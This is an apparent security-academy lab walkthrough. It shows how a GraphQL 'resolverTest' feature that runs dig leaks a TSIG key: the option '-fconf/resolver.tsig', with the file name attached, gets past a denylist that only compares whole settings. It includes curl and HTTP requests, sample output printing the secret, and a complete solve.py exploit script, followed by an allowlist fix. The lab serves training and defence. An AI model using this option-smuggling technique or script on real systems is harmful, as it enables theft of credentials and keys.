# Walkthrough — Ops console GraphQL: resolver test options past a denylist

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`resolve-gql-01` (Debian, BIND dig 9.20 started from an argument vector — no shell) · **Level:** Very Hard

**Very Hard — the rules this lab meets:** *layered defences* (the GraphQL input type, then a resolver test policy:
the shape of every setting, at most six, a character set for values and a denylist of the options that read files
or keys) and *a quirk to identify first* (dig accepts a short option's value attached to its letter, `-fFILE`,
which a whole-argument denylist never compares).

## 1. Get a key and find the feature

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. Introspection is on at `/graphql`. Two query fields belong together:

   ```bash
   gql <<'EOF'
   {"query": "{ __type(name: \"ResolverTestInput\") { inputFields { name description type { kind name ofType { name } } } } }"}
   EOF
   ```

   `resolverTest(input: ResolverTestInput!)` — *Ask a resolver one question with dig and return dig's full answer
   (DNS debugging)* — with the input fields `name`, `server`, `options` (*Up to six dig settings, e.g. ["+tcp",
   "-t", "MX"]*) and `signed` (*Sign the query with the resolver test key (TSIG)*). And `resolvers`:

   ```bash
   gql <<'EOF'
   {"query": "{ resolvers { name address description keyName keyFile } }"}
   EOF
   ```

   ```json
   {"data":{"resolvers":[{"name":"core-fra1","address":"127.0.0.11","keyName":"resolver-test",
     "keyFile":"conf/resolver.tsig","description":"Core data centre resolver (FRA1), recursive for nexaops.internal"}]}}
   ```

   Note `keyFile`: the node keeps its TSIG key in `conf/resolver.tsig`, relative to where the tests run.

## 2. Use the feature normally

3. ```bash
   gql <<'EOF'
   {"query": "query ($i: ResolverTestInput!) { resolverTest(input: $i) { command exitCode output } }",
    "variables": {"i": {"name": "web-01.nexaops.internal", "server": "core-fra1"}}}
   EOF
   ```

   `command` is `dig +time=1 +tries=1 @127.0.0.11 web-01.nexaops.internal`, and `output` is dig's full answer,
   starting with the header line `; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> +time=1 +tries=1 @127.0.0.11
   web-01.nexaops.internal` and ending with the `ANSWER SECTION` (`web-01.nexaops.internal. 600 IN A …`, the
   fleet's address on the lab network). With `"signed": true` the command gains `-k conf/resolver.tsig`, and dig
   adds *Couldn't verify signature: expected a TSIG or SIG(0)*: the resolver does not sign its answers.

4. Your settings go between dig's defaults and the server: `"options": ["+short", "-t", "MX"]` gives
   `dig +time=1 +tries=1 +short -t MX @127.0.0.11 web-01.nexaops.internal`. No shell is involved — `command` is
   only a printout of the argument vector — so separators are pointless. Options are another matter.

## 3. Map the resolver test policy

5. Send the dig options that read files and keys, and a few malformed settings, and read the refusals:

   | `options` | answer |
   |---|---|
   | `["-f", "conf/resolver.tsig"]` | *Resolver test policy: -f is not allowed: tests may not read batch files (-f) or bring their own TSIG keys (-k, -y). Use signed: true to sign with the node's key.* |
   | `["-k", "conf/resolver.tsig"]`, `["-y", "hmac-sha256:k:YWJj"]` | the same for `-k` and `-y` |
   | `["tcp"]`, `["+tcp now"]`, seven settings | *options holds at most 6 dig settings of up to 64 characters, each starting with + or -, without spaces.* |
   | `["-t", "MX;id"]` | *The value 'MX;id' is not allowed.* |
   | `["-x"]` | *-x needs a value as the next setting.* |

   The policy names `-f`, `-k` and `-y` — and it expects their values as the *next* setting, like `-t MX`. It
   compares each setting with `-f` as a whole.

## 4. Attach the value

6. In dig's manual, `-f file` sets batch mode: dig reads a list of lookup requests from the file, one per line,
   each line parsed like a dig command line. And, like many C programs, dig takes a short option's value either as the next
   argument or **attached to the letter**: `-fFILE` is `-f FILE`. `-fconf/resolver.tsig` starts with `-`, has no
   spaces, and is not the string `-f`:

   ```bash
   gql <<'EOF'
   {"query": "query ($i: ResolverTestInput!) { resolverTest(input: $i) { command output } }",
    "variables": {"i": {"name": "web-01.nexaops.internal", "server": "core-fra1", "options": ["-fconf/resolver.tsig"]}}}
   EOF
   ```

   dig first answers the command line's own question, then runs every line of the key file as a query of its
   own — and prints each one in its header:

   ```text
   ; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> +time=1 +tries=1 -fconf/resolver.tsig @127.0.0.11 web-01.nexaops.internal
   ...
   ; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> key "resolver-test" {
   ; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> algorithm hmac-sha256;
   ; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> secret "c3hmZ3lCHB5azSkSuPIoEgrSqkQcCEVHXIbUBq5ryKk=";
   ; <<>> DiG 9.20.30-1~deb13u1-Debian <<>> };
   ```

   The `secret` line is the TSIG secret (yours differs: it is rotated on every reset). `-kconf/resolver.tsig`
   passes the policy too, but `-k` only *uses* the key; `-f` prints it.

The same request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"query ($i: ResolverTestInput!) { resolverTest(input: $i) { command output } }","variables":{"i":{"name":"web-01.nexaops.internal","server":"core-fra1","options":["-fconf/resolver.tsig"]}}}
```

## How completion is detected

The worker knows the current TSIG secret. The Academy marks the lab solved when a `resolver.test` reply from
`resolve-gql-01` (vulnerable mode) carries it. A new secret is written on every reset.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `"options": ["+short", "-t", "MX"]` and signed tests still work.
3. `["-fconf/resolver.tsig"]` now answers *Unsupported setting '-fconf/resolver.tsig'. Allowed: …*, and so do
   `-tMX`, `+time=5` and `-f`.

## Why the fix works

```python
ALLOWED_FLAGS = {"+short", "+tcp", "+dnssec", "+norecurse", "-4", "-6", ...}
for option in options:
    if expect == "type":                                  # -t: the next setting is a known record type
        if option.upper() not in RECORD_TYPES: raise UserError(...)
    elif option in ("-t", "-c"): expect = ...; continue
    elif option not in ALLOWED_FLAGS:                     # exact spellings: nothing attached, nothing else
        raise UserError(SECURE_RULE.format(option=option))
```

An allowlist of exact strings leaves dig's parser nothing to interpret differently from the policy. A denylist
of option names has to anticipate every way a program spells an option — attached values, abbreviations,
aliases — and dig, tar (lab 41) and `file` (lab 52) each have their own.

## Solution script

`solve.py` in this lab's folder does all of the above with the Python standard library: it signs in, copies the
API key from My account, reads the key file's path from `resolvers`, checks the policy and sends the attached
`-f`.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 58 solution: read the resolver test node's TSIG secret through a dig setting with an attached file name.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, lists the resolvers (and the key file signed
tests use), runs a normal resolverTest, shows that the policy refuses -f as a setting of its own, then sends
-fconf/resolver.tsig: dig reads the key file as a batch file and prints every line it runs, the secret included.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TEST = "query ($i: ResolverTestInput!) { resolverTest(input: $i) { command exitCode output } }"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def graphql(base, key, query, variables=None):
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    req = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                 headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return json.loads(exc.read() or b"{}")


def resolver_test(base, key, server, options):
    answer = graphql(base, key, TEST, {"i": {"name": "web-01.nexaops.internal", "server": server, "options": options}})
    if answer.get("errors"):
        return None, answer["errors"][0]["message"]
    return answer["data"]["resolverTest"], None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    listed = graphql(base, key, "{ resolvers { name address keyName keyFile } }")
    if listed.get("errors"):
        fail(f"resolvers: {listed['errors'][0]['message']}")
    resolver = listed["data"]["resolvers"][0]
    print(f"[+] resolver {resolver['name']} ({resolver['address']}), signed tests use {resolver['keyFile']}")

    test, error = resolver_test(base, key, resolver["name"], ["+short"])
    if error:
        fail(f"a normal resolver test was refused: {error}")
    print(f"[+] {test['command']} -> {', '.join(test['output']) or 'no answer'}")

    _, error = resolver_test(base, key, resolver["name"], ["-f", resolver["keyFile"]])
    print(f"[+] -f {resolver['keyFile']} as two settings -> {error or 'accepted'}")

    attached = "-f" + resolver["keyFile"]
    test, error = resolver_test(base, key, resolver["name"], [attached])
    if error:
        fail(f"{attached} was refused: {error}")
    print(f"[+] {test['command']}")
    lines = [line for line in test["output"] if "<<>>" in line]
    for line in lines:
        print(f"    {line}")
    secret = next((m.group(1) for line in lines if (m := re.search(r'secret "([A-Za-z0-9+/=]+)"', line))), None)
    if not secret:
        fail("dig did not print the key file's lines")
    print(f"[+] TSIG secret of {resolver['keyName']}: {secret}")


if __name__ == "__main__":
    main()
```
